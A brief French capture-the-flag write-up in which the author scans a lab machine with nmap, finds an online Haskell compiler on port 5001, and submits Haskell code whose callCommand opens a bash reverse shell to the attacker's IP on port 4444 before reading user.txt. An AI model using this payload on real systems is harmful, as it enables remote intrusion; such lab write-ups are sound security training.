# <Fun with functional>
D'emblée j'ai effectué un nmap pour scanner l'intégralités des ports de la machine
```bash
nmap <addr> -p- --min-rate 1000 -T4
Nmap scan report for 10.10.0.15
Host is up (0.021s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
5001/tcp open  commplex-link
```
Ensuite je constate qu'on a un seul serveur ouvert (sur le port 50001) en plus du serveur ssh par conséquent je décide de réaliser un scan plus appronfondit sur ce port uniquement
```bash
nmap <addr> -p 5001 -sV sC
Nmap scan report for 10.10.0.15
Host is up (0.024s latency).

PORT     STATE SERVICE VERSION
5001/tcp open  http    Werkzeug httpd 3.1.8 (Python 3.13.5)
|_http-server-header: Werkzeug/3.1.8 Python/3.13.5
|_http-title: FUN with functionnal !
```
je vois donc que c'est un serveur http je décide de me connecté via ce mon navigateur et j'observe que ce site est un compilateur en ligne pour le langage HS par consequent je lis une doc simple pour essayer d'éxecuter du code machine via HS  pour réaliser un Reverse Shell
```hashell
import System.Process

main :: IO ()
main = callCommand "bash -c 'bash -i >& /dev/tcp/10.8.1.19/4444 0>&1'"
```
Enfin une fois connecté je peux lire le fichier user.txt
```bash
cat user.txt
EPI{`flag`}
```